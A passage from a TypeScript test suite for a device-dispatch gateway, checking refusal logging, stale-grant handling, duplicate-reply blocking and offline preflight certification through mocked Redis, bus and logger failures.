  const holder = await start(["gateway"]);
  const cleanup: (() => Promise<void>)[] = [() => holder.close()];
  try {
    const worker = await start(["api", "worker"]);
    cleanup.unshift(() => worker.close());
    expect(() => worker.app.get(DialInGateway)).toThrow();
    const caller = worker.app
      .get(DialInRelay)
      .installIsolatedForTest(worker.app.get(KernelDb), optIn);
    cleanup.unshift(async () => {
      await caller.dispose();
    });
    const serving = await holder.app
      .get(DialInGateway)
      .installIsolatedForTest(holder.app.get(KernelDb), optIn);
    cleanup.unshift(async () => {
      await serving.dispose();
    });
    const socket = await connect(holder, m);
    const deviceId = m.who.deviceId;
    const capture = (ms = 10000, work?: ExpectedWork) =>
      scoped(() => caller.capture(deviceId, "work", ms, undefined, work));
    await exerciseWork({ m, socket, deviceId, capture }, worker);
  } finally {
    for (const close of cleanup) await close();
  }
});

describe("refusal reason diagnostics", () => {
  const refusalRecords = (gwLog: { mock: { calls: unknown[][] } }) =>
    gwLog.mock.calls
      .filter((call) => call[0] === "Isolated device dispatch refused")
      .map((call) => call[1] as Record<string, unknown>);

  it("logs correlated gateway.take and broker.device_access refusals via existing relayId", async () => {
    setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
    const gwLog = vi.spyOn(a.app.get(DialInGateway).log, "warn");
    const brokerWarn = vi.fn();
    try {
      const x = await setup();
      const correlationId = randomUUID();
      let takeRelayId = "";
      const block = barrier(a, "take");
      await expect(
        answer(
          {
            mode: "org",
            orgId,
            deadline: performance.now() + 10_000,
            refusalCorrelation: { correlationId, attempt: 1 },
          },
          new AbortController().signal,
          async () => {
            const c = await x.capture();
            takeRelayId = c.gateway.requestId();
            try {
              const sending = transmit(c);
              await block.hit;
              await advance(x.m);
              block.release();
              const err = await sending;
              throw err;
            } finally {
              c.dispose();
            }
          },
          "ensureHostService",
          { warn: brokerWarn },
        ),
      ).rejects.toSatisfy(
        (e: unknown) =>
          e instanceof IsolatedRpcError &&
          e.code === "refused" &&
          e.message === "Isolated RPC call refused",
      );
      expect(refusalRecords(gwLog)).toContainEqual({
        stage: "gateway.take",
        reason: "GRANT_STALE",
        relayId: takeRelayId,
      });
      expect(brokerWarn).toHaveBeenCalledWith("Isolated device dispatch refused", {
        stage: "broker.device_access",
        reason: "TRANSPORT_UNAVAILABLE",
        relayId: takeRelayId,
        correlationId,
        attempt: 1,
      });
      expect(requests(x.socket)).toEqual([]);
    } finally {
      gwLog.mockRestore();
      resetRefusalRateLimiter();
    }
  });

  it("logs gateway.write refusal with relayId when grant changes after take", async () => {
    setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
    const gwLog = vi.spyOn(a.app.get(DialInGateway).log, "warn");
    try {
      const x = await setup();
      const c = await x.capture();
      const writeRelayId = c.gateway.requestId();
      const machines = a.app.get(DialInMachines);
      const actual = machines.dispatchGeneration.bind(machines);
      const checked = gate();
      const go = gate();
      releases.add(go.open);
      const guard = vi
        .spyOn(machines, "dispatchGeneration")
        .mockImplementationOnce(async (...args) => {
          const generation = await actual(...args);
          checked.open();
          await go.promise;
          return generation;
        });
      try {
        const sent = transmit(c);
        await checked.promise;
        await advance(x.m);
        go.open();
        expect(isDeviceRequestNotSent(await sent)).toBe(true);
      } finally {
        guard.mockRestore();
        c.dispose();
      }
      expect(refusalRecords(gwLog)).toContainEqual({
        stage: "gateway.write",
        reason: "GRANT_STALE",
        relayId: writeRelayId,
      });
      expect(requests(x.socket)).toEqual([]);
    } finally {
      gwLog.mockRestore();
      resetRefusalRateLimiter();
    }
  });

  it("logs gateway.reply refusal with relayId without adding fields to the wire frame", async () => {
    setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
    const gwLog = vi.spyOn(a.app.get(DialInGateway).log, "warn");
    try {
      const x = await setup();
      const c = await x.capture();
      const replyRelayId = c.gateway.requestId();
      const sent = transmit(c);
      const req = await waitFor(async () => requests(x.socket)[0]);
      expect(req.id).toBe(replyRelayId);
      // Wire frame carries no extra diagnostic fields.
      expect(Object.keys(req).sort()).toEqual(["body", "deadlineMs", "id", "type"]);
      await advance(x.m);
      await completedReply(x.socket, req.id, { ok: true, result: x.debt.pair.expected });
      expect(await sent).toSatisfy(isSandboxOperationOutcomeUnknownError);
      c.dispose();
      expect(refusalRecords(gwLog)).toContainEqual({
        stage: "gateway.reply",
        reason: "GRANT_STALE",
        relayId: replyRelayId,
      });
    } finally {
      gwLog.mockRestore();
      resetRefusalRateLimiter();
    }
  });

  it("keeps gateway refusal semantics intact when the logger throws", async () => {
    setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
    const gwLog = vi.spyOn(a.app.get(DialInGateway).log, "warn").mockImplementation(() => {
      throw new Error("gateway log sink down");
    });
    try {
      const x = await setup();
      const c = await x.capture();
      const block = barrier(a, "take");
      const sent = transmit(c);
      await block.hit;
      await advance(x.m);
      block.release();
      expect(isDeviceRequestNotSent(await sent)).toBe(true);
      expect(requests(x.socket)).toEqual([]);
      c.dispose();
    } finally {
      gwLog.mockRestore();
      resetRefusalRateLimiter();
    }
  });

  it.each(["first", "final"] as const)(
    "preserves take refusal phase and CHECK_FAILED when %s local check throws inside authenticateIsolatedItem",
    async (which) => {
      setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
      const gw = a.app.get(DialInGateway);
      const gwLog = vi.spyOn(gw.log, "warn");
      const machines = a.app.get(DialInMachines);
      const actualMaxFrame = gw.maxFrameBytes.bind(gw);
      const actualDispatch = machines.dispatchGeneration.bind(machines);
      let throwNextMaxFrame = false;
      let armOnNextDispatch = false;
      const maxFrameSpy = vi.spyOn(gw, "maxFrameBytes").mockImplementation(() => {
        if (throwNextMaxFrame) {
          throwNextMaxFrame = false;
          throw new Error(`local check ${which} exploded`);
        }
        return actualMaxFrame();
      });
      const dispatchSpy = vi
        .spyOn(machines, "dispatchGeneration")
        .mockImplementation(async (...args) => {
          const gen = await actualDispatch(...args);
          if (armOnNextDispatch) {
            armOnNextDispatch = false;
            throwNextMaxFrame = true;
          }
          return gen;
        });
      try {
        const x = await setup();
        const c = await x.capture();
        const id = c.gateway.requestId();
        const claimed = which === "first" ? barrier(a, "claim", true) : undefined;
        try {
          if (which === "final") armOnNextDispatch = true;
          const sent = transmit(c);
          if (claimed) {
            await claimed.hit;
            throwNextMaxFrame = true;
            claimed.release();
          }
          expect(isDeviceRequestNotSent(await sent)).toBe(true);
        } finally {
          c.dispose();
        }
        const state = await x.cache.hgetall(x.keys.state(id));
        expect(state.phase).toBe("refused");
        expect(state.refusal).toBe("take");
        expect(state.closed).toBeUndefined();
        expect(state.ended).toBeUndefined();
        expect(requests(x.socket)).toEqual([]);
        expect(refusalRecords(gwLog)).toContainEqual({
          stage: "gateway.take",
          reason: "CHECK_FAILED",
          relayId: id,
        });
      } finally {
        dispatchSpy.mockRestore();
        maxFrameSpy.mockRestore();
        gwLog.mockRestore();
        resetRefusalRateLimiter();
      }
    },
  );

  it.each(["first", "final"] as const)(
    "closes reply and blocks duplicate reply success when %s local check throws inside authenticateIsolatedItem",
    async (which) => {
      setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
      const gw = a.app.get(DialInGateway);
      const gwLog = vi.spyOn(gw.log, "warn");
      const machines = a.app.get(DialInMachines);
      const actualMaxFrame = gw.maxFrameBytes.bind(gw);
      const actualDispatch = machines.dispatchGeneration.bind(machines);
      let throwNextMaxFrame = false;
      let armOnNextDispatch = false;
      const maxFrameSpy = vi.spyOn(gw, "maxFrameBytes").mockImplementation(() => {
        if (throwNextMaxFrame) {
          throwNextMaxFrame = false;
          throw new Error(`reply local check ${which} exploded`);
        }
        return actualMaxFrame();
      });
      const dispatchSpy = vi
        .spyOn(machines, "dispatchGeneration")
        .mockImplementation(async (...args) => {
          const gen = await actualDispatch(...args);
          if (armOnNextDispatch) {
            armOnNextDispatch = false;
            throwNextMaxFrame = true;
          }
          return gen;
        });
      try {
        const x = await setup();
        const c = await x.capture();
        const id = c.gateway.requestId();
        const actualHmget = x.cache.hmget.bind(x.cache);
        let armOnHmget = false;
        const hmgetSpy = vi.spyOn(x.cache, "hmget").mockImplementation((async (
          ...args: Parameters<typeof actualHmget>
        ) => {
          const result = await actualHmget(...args);
          if (armOnHmget && String(args[0]) === x.keys.state(id)) {
            armOnHmget = false;
            throwNextMaxFrame = true;
          }
          return result;
        }) as typeof actualHmget);
        try {
          const sent = transmit(c);
          const req = await waitFor(async () => requests(x.socket)[0]);
          expect(req.id).toBe(id);
          if (which === "first") armOnHmget = true;
          else armOnNextDispatch = true;
          await completedReply(x.socket, req.id, { ok: true, result: x.debt.pair.expected });

          const afterFirst = await x.cache.hgetall(x.keys.state(id));
          expect(afterFirst.phase).toBe("may-have-sent");
          expect(afterFirst.refusal).toBeUndefined();
          expect(afterFirst.closed).toBe("1");
          expect(afterFirst.ended).toBeUndefined();
          expect(refusalRecords(gwLog)).toContainEqual({
            stage: "gateway.reply",
            reason: "CHECK_FAILED",
            relayId: id,
          });

          // Repeating the exact same reply must not turn into a successful answer.
          await completedReply(x.socket, req.id, { ok: true, result: x.debt.pair.expected });
          const afterSecond = await x.cache.hgetall(x.keys.state(id));
          expect(afterSecond.phase).toBe("may-have-sent");
          expect(afterSecond.refusal).toBeUndefined();
          expect(afterSecond.closed).toBe("1");
          expect(afterSecond.ended).toBe("1");
          expect(await x.cache.get(x.keys.result(id))).toBeNull();
          expect(await sent).toSatisfy(isSandboxOperationOutcomeUnknownError);
        } finally {
          hmgetSpy.mockRestore();
          c.dispose();
        }
      } finally {
        dispatchSpy.mockRestore();
        maxFrameSpy.mockRestore();
        gwLog.mockRestore();
        resetRefusalRateLimiter();
      }
    },
  );

  it("does not log refusal when ANSWER succeeds and post-answer publish fails", async () => {
    setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
    const gw = a.app.get(DialInGateway);
    const gwLog = vi.spyOn(gw.log, "warn");
    const actualPublish = gw.bus.publish.bind(gw.bus);
    let failTopic: string | undefined;
    const publishSpy = vi.spyOn(gw.bus, "publish").mockImplementation(async (topic, payload) => {
      if (failTopic && topic === failTopic) {
        failTopic = undefined;
        throw new Error("bus publish failed after answer");
      }
      return actualPublish(topic, payload);
    });
    try {
      const x = await setup();
      const c = await x.capture();
      const id = c.gateway.requestId();
      try {
        const sent = transmit(c);
        const req = await waitFor(async () => requests(x.socket)[0]);
        failTopic = `device.res.${id}`;
        await completedReply(x.socket, req.id, { ok: true, result: x.debt.pair.expected });
        expect(await x.cache.hget(x.keys.state(id), "phase")).toBe("answered");
        expect(refusalRecords(gwLog).filter((r) => r.relayId === id)).toEqual([]);
        await sent;
      } finally {
        c.dispose();
      }
    } finally {
      publishSpy.mockRestore();
      gwLog.mockRestore();
      resetRefusalRateLimiter();
    }
  });

  it("does not log DRAIN_STOP_PENDING when draining flips from true to false before send", async () => {
    setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
    const gw = a.app.get(DialInGateway);
    const gwLog = vi.spyOn(gw.log, "warn");
    try {
      const x = await setup();
      const { connections } = x.socket.gateway as unknown as {
        connections: ReadonlySet<{ connectionId: string; draining: boolean }>;
      };
      const conn = required(
        [...connections].find((entry) => entry.connectionId === x.socket.ready.connectionId),
      );
      conn.draining = true;
      const c = await x.capture();
      const id = c.gateway.requestId();
      const reserved = barrier(a, "reserve", true);
      try {
        const sent = transmit(c);
        await reserved.hit;
        conn.draining = false;
        reserved.release();
        await waitFor(async () => {
          const hits = refusalRecords(gwLog).filter(
            (r) => r.stage === "gateway.write" && r.relayId === id,
          );
          return hits.length > 0 ? hits : undefined;
        });
        expect(requests(x.socket)).toEqual([]);
        expect(refusalRecords(gwLog)).not.toContainEqual({
          stage: "gateway.write",
          reason: "DRAIN_STOP_PENDING",
          relayId: id,
        });
        expect(refusalRecords(gwLog)).toContainEqual({
          stage: "gateway.write",
          reason: "CHECK_FAILED",
          relayId: id,
        });
        c.dispose();
        await sent;
      } finally {
        c.dispose();
      }
    } finally {
      gwLog.mockRestore();
      resetRefusalRateLimiter();
    }
  });

  it.each(["claim", "reserve"] as const)(
    "logs CHECK_FAILED rather than LEASE_LOST when %s returns 0",
    async (script) => {
      setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
      const gw = a.app.get(DialInGateway);
      const gwLog = vi.spyOn(gw.log, "warn");
      const redis = gw.redis;
      const actualEval = redis.eval.bind(redis);
      try {
        const x = await setup();
        const c = await x.capture();
        const id = c.gateway.requestId();
        let armed = true;
        const evalSpy = vi.spyOn(redis, "eval").mockImplementation((async (
          ...args: Parameters<typeof actualEval>
        ) => {
          if (armed && String(args[0]).includes(`isolated:${script}`)) {
            armed = false;
            return 0;
          }
          return actualEval(...args);
        }) as typeof actualEval);
        try {
          const sent = transmit(c);
          const stage = script === "claim" ? "gateway.take" : "gateway.write";
          await waitFor(async () => {
            const hits = refusalRecords(gwLog).filter((r) => r.stage === stage && r.relayId === id);
            return hits.length > 0 ? hits : undefined;
          });
          expect(refusalRecords(gwLog)).toContainEqual({
            stage,
            reason: "CHECK_FAILED",
            relayId: id,
          });
          expect(refusalRecords(gwLog)).not.toContainEqual({
            stage,
            reason: "LEASE_LOST",
            relayId: id,
          });
          c.dispose();
          await sent;
        } finally {
          evalSpy.mockRestore();
          c.dispose();
        }
      } finally {
        gwLog.mockRestore();
        resetRefusalRateLimiter();
      }
    },
  );

  it.each(["caller", "close"] as const)(
    "does not log gateway.write refusal when a pending probe ends via normal %s",
    async (mode) => {
      setRefusalRateLimiter(createRefusalRateLimiter({ maxPerWindow: 100 }));
      const gw = a.app.get(DialInGateway);
      const gwLog = vi.spyOn(gw.log, "warn");
      try {
        const x = await networkSetup();
        const id = x.c.gateway.requestId();
        try {
          const { connections } = x.socket.gateway as unknown as {
            connections: ReadonlySet<{
              connectionId: string;
              probes: Map<string, { cancel(): void }>;
              shutdown(): Promise<void>;
            }>;
          };
          const conn = required(
            [...connections].find((entry) => entry.connectionId === x.socket.ready.connectionId),
          );
          expect(conn.probes.size).toBe(1);
          if (mode === "caller") {
            for (const probe of conn.probes.values()) probe.cancel();
          } else {
            await conn.shutdown();
          }
          expect(isDeviceRequestNotSent(await x.sent)).toBe(true);
          expect(refusalRecords(gwLog).filter((r) => r.relayId === id)).toEqual([]);
        } finally {
          x.c.dispose();
        }
      } finally {
        gwLog.mockRestore();
        resetRefusalRateLimiter();
      }
    },
  );
});

it.each(["offline", "publication", "recheck", "malformed", "ordinary", "unknown"])(
  "certifies only an isolated answer with offline preflight proof (%s)",
  async (scenario) => {
    const s = await seam();
    const { cache, deviceId } = s.x;
    const conversationId = randomUUID();
    const lease = deviceLeaseKey(deviceId);
    const publication = deviceTransportKey(deviceId, required(await cache.get(lease)));
    const capture = s.x.caller.capture.bind(s.x.caller);
    const captureSpy = vi.spyOn(s.x.caller, "capture");
    if (scenario === "malformed") await cache.set(publication, "{}", "PX", 60000);
    else if (scenario === "unknown")
      captureSpy.mockRejectedValueOnce(new Error("Isolated dispatch refused"));
    else if (scenario === "recheck")
      captureSpy.mockImplementationOnce(async (...args) => {
        const handle = await capture(...args);
        await cache.del(lease);
        return handle;
      });
    else await cache.del(scenario === "publication" ? publication : lease);
    const admission = {
      orgId,
      deviceId,
      accountId: s.owner,
      conversationId,
      service: "local-agents.agents",
      placementId: randomUUID(),
      treeId: randomUUID(),
      initiator: "person",
      root: "/work",
      cwd: "/work",
      agent: "codex",
      mode: "read-only",
      modeDigest: "1f02e8ecd58f89c06ff6ebac4885947bbace17e3da81851df5bd9d9df23b097e",
      action: {
        kind: "answer",
        turnId: "m",
        requestId: "q",
        optionId: "no",
        decision: "deny",
        route: "web",
      },
    } as const;
    const before = requests(s.x.socket).length;
    const result = await scoped(() =>
      s.as(accountAuthority({ accountId: s.owner, conversationId }))((p, signal) =>
        p.serviceRequest?.(s.h, admission.service, Buffer.from("answer"), {
          timeoutMs: 5000,
          signal,
          ...(scenario !== "ordinary" && { admission }),
        }),
      ),
    ).then(
      () => undefined,
      (e: unknown) => e,
    );
    expect(result).toBeInstanceOf(Error);
    expect(requests(s.x.socket)).toHaveLength(before);
    expect(captureSpy).toHaveBeenCalledTimes(1);
    expect(isDeviceRequestNotSent(result)).toBe(
      ["offline", "publication", "recheck"].includes(scenario),
    );
    if (isDeviceRequestNotSent(result))
      expect(result).toMatchObject({ cause: { code: "device.offline" } });
  },
);

it("does not certify an offline recheck once the isolated answer has left the queue", async () => {
  const x = await workSetup();
  const service = { op: "service.request", timeoutMs: 5000, answer: true } as const;
  const capture = await scoped(() =>
    x.caller.capture(x.deviceId, "work", 60000, undefined, service),
  );
  releases.add(capture.dispose);
  const id = capture.gateway.requestId();
  const body = {
    op: service.op,
    name: "local-agents.agents",
    body: "aGk=",
    timeoutMs: service.timeoutMs,
  };
  const sent = transmit(capture, 60000, { frame: { type: "req", id, deadlineMs: 60000, body } });
  await waitFor(async () => requests(x.socket).find((r) => r.id === id));
  await x.cache.del(deviceLeaseKey(x.deviceId));
  await expect(scoped(() => capture.check())).rejects.toThrow();
  expect(capture.offlineBeforeEnqueue).toBeTypeOf("function");
  expect(capture.offlineBeforeEnqueue?.()).toBeUndefined();
  capture.dispose();
  const result = await sent;
  expect(isDeviceRequestNotSent(result)).toBe(false);
  expect(result).toSatisfy(isSandboxOperationOutcomeUnknownError);
});
